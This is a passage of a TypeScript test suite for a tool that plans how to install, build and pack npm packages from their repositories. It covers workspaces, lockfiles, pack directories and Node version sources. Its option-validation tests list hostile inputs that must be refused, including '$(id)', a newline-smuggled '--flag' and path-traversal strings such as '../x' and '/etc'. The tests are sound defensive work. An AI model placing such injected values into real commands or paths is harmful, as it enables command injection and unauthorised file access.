    const result = plan(
      inspection({
        packages: [
          { ...top, hasWorkspaces: true },
          { ...sdk, scripts: { build: "tsc" } },
        ],
      }),
      target,
      { sourcePackage: "@new/sdk" },
    );
    expect(result.build?.argv).toContain("@new/sdk");
    expect(result.build?.argv).not.toContain("@old/sdk");
  });

  it("packs a directory the build creates, with npm when the project uses Yarn Berry", () => {
    const result = plan(repo, target, {
      sourcePackage: "@new/sdk",
      packDir: "dist/sdk-typescript",
      buildCommand: "cd .. && yarn nx build sdk-typescript",
    });
    expect(result.packDir).toBe(`${REPO_DIR}/dist/sdk-typescript`);
    expect(result.pack).toEqual({
      argv: ["npm", "pack", "--pack-destination", OUT_DIR],
      cwd: `${REPO_DIR}/dist/sdk-typescript`,
    });
    // The version goes into the source before the build and into the new package.json after it.
    expect(result.setVersion).toBe("0.244.0");
    expect(result.setVersionDir).toBe(`${REPO_DIR}/sdk-typescript`);
    expect(result.packedManifest).toEqual({ name: "@old/sdk", version: "0.244.0" });
    expect(result.warnings).toContain(
      "packed dist/sdk-typescript instead of sdk-typescript because --pack-dir says so",
    );
  });

  it("keeps the project's own packer otherwise, and wins over publishConfig.directory", () => {
    const pkg: PackageInfo = {
      ...single,
      packageManager: "pnpm@10.4.1",
      publishConfig: { directory: "../refused" },
    };
    const result = plan(inspection({ packages: [pkg] }), undefined, { packDir: "out" });
    expect(result.pack).toEqual({
      argv: ["corepack", "pnpm@10.4.1", "pack", "--pack-destination", OUT_DIR],
      cwd: `${REPO_DIR}/out`,
    });
    expect(result.packedManifest).toBeUndefined();
  });

  it("accepts a private source only when another directory is packed", () => {
    const pkg: PackageInfo = { ...single, private: true };
    const run = (overrides: { packDir?: string }) =>
      planBuild({
        inspection: inspection({ packages: [pkg] }),
        target: { name: "tiny", version: "1.0.0" },
        overrides,
      });
    expect(run({})).toEqual({ ok: false, reason: "tiny at . is marked private" });
    expect(run({ packDir: "dist" }).ok).toBe(true);
  });

  it("changes nothing in the plan without the options", () => {
    const result = plan(inspection({ packages: [single] }));
    for (const key of ["sourceName", "packedManifest", "setVersionDir"]) {
      expect(result).not.toHaveProperty(key);
    }
  });
});

describe("parseSourcePackageOption and parsePackDirOption", () => {
  it("accept plain values and leave an absent option out", () => {
    expect(parseSourcePackageOption(undefined)).toBeUndefined();
    expect(parseSourcePackageOption(" @scope/name ")).toBe("@scope/name");
    expect(parsePackDirOption(undefined)).toBeUndefined();
    expect(parsePackDirOption("./dist/pkg/")).toBe("dist/pkg");
    expect(parsePackDirOption("dist")).toBe("dist");
  });

  it.each(["", " ", "@scope", "a b", "name@1.0.0", "../x", "name\n--flag", "$(id)"])(
    "refuse %j as a package name",
    (value) => {
      expect(() => parseSourcePackageOption(value)).toThrow(ToolError);
    },
  );

  it.each([
    "",
    ".",
    "/",
    "/etc",
    "..",
    "../x",
    "a/../../b",
    "a//b",
    "a/./b",
    "a\\b",
    "a\0b",
    "a\nb",
  ])("refuse %j as a directory", (value) => {
    expect(() => parsePackDirOption(value, 'Input "pack-dir"')).toThrow(
      'Input "pack-dir" must be a directory below the repository root',
    );
  });
});

describe("planBuild: the project is in a folder of the repository", () => {
  const files = (overrides: Partial<ProjectFiles> = {}): ProjectFiles => ({
    lockfiles: [],
    lockfileDetails: {},
    nodeVersionFiles: {},
    hasYarnrcYml: false,
    hasPnpmWorkspace: false,
    hasLernaJson: false,
    ...overrides,
  });
  const target = { name: "@scope/conventions", version: "2.18.1" };
  const pkg: PackageInfo = {
    dir: "js/packages/conventions",
    name: target.name,
    version: target.version,
    scripts: { prebuild: "rimraf dist", build: "tsc" },
  };
  const pnpmFiles = files({
    lockfiles: ["pnpm-lock.yaml"],
    lockfileDetails: { pnpm: "9.0" },
    hasPnpmWorkspace: true,
  });
  const jsRoot: PackageInfo = {
    dir: "js",
    name: "tooling",
    private: true,
    packageManager: "pnpm@10.29.3",
    project: pnpmFiles,
  };
  const JS_DIR = `${REPO_DIR}/js`;

  it("installs and builds from the workspace folder (Arize-ai/openinference)", () => {
    const result = plan(inspection({ packages: [jsRoot, pkg] }), target);
    expect(result.manager).toEqual({
      name: "pnpm",
      spec: "pnpm@10.29.3",
      source: "packageManager field",
    });
    expect(result.install).toEqual({
      argv: ["corepack", "pnpm@10.29.3", "install", "--frozen-lockfile", "--ignore-scripts"],
      cwd: JS_DIR,
    });
    expect(result.rebuildDeps?.cwd).toBe(JS_DIR);
    expect(result.build).toEqual({
      argv: ["corepack", "pnpm@10.29.3", "--filter", `${target.name}...`, "run", "build"],
      cwd: JS_DIR,
    });
    expect(result.buildSource).toBe('"build" script of js/packages/conventions (run from js)');
    expect(result.pack.cwd).toBe(`${JS_DIR}/packages/conventions`);
    expect(result.packageDir).toBe("js/packages/conventions");
    expect(result.warnings).toEqual([]);
  });

  it("names the lockfile by its path when it decides the package manager", () => {
    const root = { ...jsRoot, packageManager: undefined };
    expect(plan(inspection({ packages: [root, pkg] }), target).manager).toEqual({
      name: "pnpm",
      spec: "pnpm@10",
      source: "js/pnpm-lock.yaml (lockfileVersion 9.0)",
    });
  });

  it("prefers the workspace folder over a package.json at the repository root", () => {
    const top: PackageInfo = { dir: ".", name: "repo", private: true, scripts: { build: "make" } };
    const result = plan(
      inspection({ packages: [top, jsRoot, pkg], lockfiles: ["package-lock.json"] }),
      target,
    );
    expect(result.manager.name).toBe("pnpm");
    expect(result.install?.cwd).toBe(JS_DIR);
  });

  it("npm workspaces: the build script of the folder, run there", () => {
    const root: PackageInfo = {
      dir: "js",
      private: true,
      hasWorkspaces: true,
      scripts: { build: "tsc -b" },
      project: files({ lockfiles: ["package-lock.json"] }),
    };
    const result = plan(inspection({ packages: [root, { ...pkg, scripts: {} }] }), target);
    expect(result.install).toEqual({ argv: ["npm", "ci", "--ignore-scripts"], cwd: JS_DIR });
    expect(result.build).toEqual({ argv: ["npm", "run", "build"], cwd: JS_DIR });
    expect(result.buildSource).toBe('"build" script of js');
    expect(result.manager.source).toBe("js/package-lock.json");
  });

  it("finds a workspace folder without a lockfile only when the root has no package.json", () => {
    const root: PackageInfo = { dir: "js", private: true, hasWorkspaces: true };
    const alone = plan(inspection({ packages: [root, pkg] }), target);
    expect(alone.install).toEqual({ argv: ["npm", "install", "--ignore-scripts"], cwd: JS_DIR });
    expect(alone.warnings).toEqual([
      "no lockfile found: dependency versions are not pinned, so the rebuild may drift",
    ]);

    const top: PackageInfo = { dir: ".", private: true, hasWorkspaces: true };
    const both = plan(
      inspection({ packages: [top, root, pkg], lockfiles: ["package-lock.json"] }),
      target,
    );
    expect(both.install?.cwd).toBe(REPO_DIR);
  });

  it("uses the lockfile next to a package that is alone in its folder", () => {
    const lone: PackageInfo = {
      ...pkg,
      dir: "clients/js",
      project: files({ lockfiles: ["package-lock.json"] }),
    };
    const result = plan(inspection({ packages: [lone] }), target);
    expect(result.install).toEqual({
      argv: ["npm", "ci", "--ignore-scripts"],
      cwd: `${REPO_DIR}/clients/js`,
    });
    expect(result.build?.cwd).toBe(`${REPO_DIR}/clients/js`);
    expect(result.buildSource).toBe('"build" script of clients/js');
    expect(result.warnings).toEqual([]);
  });

  it("refuses bun there too, instead of installing without its lockfile", () => {
    const lone: PackageInfo = { ...pkg, project: files({ lockfiles: ["bun.lock"] }) };
    const result = planBuild({ inspection: inspection({ packages: [lone] }), target });
    expect(result).toEqual({ ok: false, reason: "bun lockfiles are not supported yet" });
  });

  it("keeps installing at the repository root when only the package has its own lockfile", () => {
    const top: PackageInfo = { dir: ".", private: true, hasWorkspaces: true };
    const member: PackageInfo = {
      ...pkg,
      dir: "packages/conventions",
      project: files({ lockfiles: ["package-lock.json"] }),
    };
    const result = plan(
      inspection({
        packages: [top, member],
        lockfiles: ["yarn.lock"],
        lockfileDetails: { yarnBerry: true },
      }),
      target,
    );
    expect(result.manager.name).toBe("yarn-berry");
    expect(result.install?.cwd).toBe(REPO_DIR);
  });

  it("keeps a pnpm workspace whose root has no package.json", () => {
    const member: PackageInfo = {
      ...pkg,
      dir: "packages/conventions",
      project: files({ lockfiles: ["package-lock.json"] }),
    };
    const result = plan(
      inspection({
        packages: [member],
        lockfiles: ["pnpm-lock.yaml"],
        lockfileDetails: { pnpm: "9.0" },
        hasPnpmWorkspace: true,
      }),
      target,
    );
    expect(result.manager.name).toBe("pnpm");
  });

  it("reads the Node version from the folder first, then from the repository root", () => {
    const withNode = (names: Record<string, string>): PackageInfo => ({
      ...jsRoot,
      project: { ...pnpmFiles, nodeVersionFiles: names },
    });
    const node = (root: PackageInfo, nodeVersionFiles = {}, workflow: string | null = null) => {
      const { nodeMajor, nodeSource } = plan(
        inspection({ packages: [root, pkg], nodeVersionFiles, workflow }),
        target,
      );
      return [nodeMajor, nodeSource];
    };
    const top = { ".nvmrc": "20" };
    expect(node(withNode({ ".nvmrc": "24" }), top)).toEqual([24, "js/.nvmrc"]);
    expect(node(withNode({ ".tool-versions": "nodejs 24.1.0" }), top)).toEqual([
      24,
      "js/.tool-versions",
    ]);
    expect(node(withNode({}), top)).toEqual([20, ".nvmrc"]);
    expect(node(withNode({ ".nvmrc": "24" }), top, "node-version-file: ./js/.nvmrc")).toEqual([
      24,
      "workflow node-version-file js/.nvmrc",
    ]);
    expect(node(withNode({ ".nvmrc": "24" }), top, "node-version-file: .nvmrc")).toEqual([
      20,
      "workflow node-version-file .nvmrc",
    ]);
  });
});
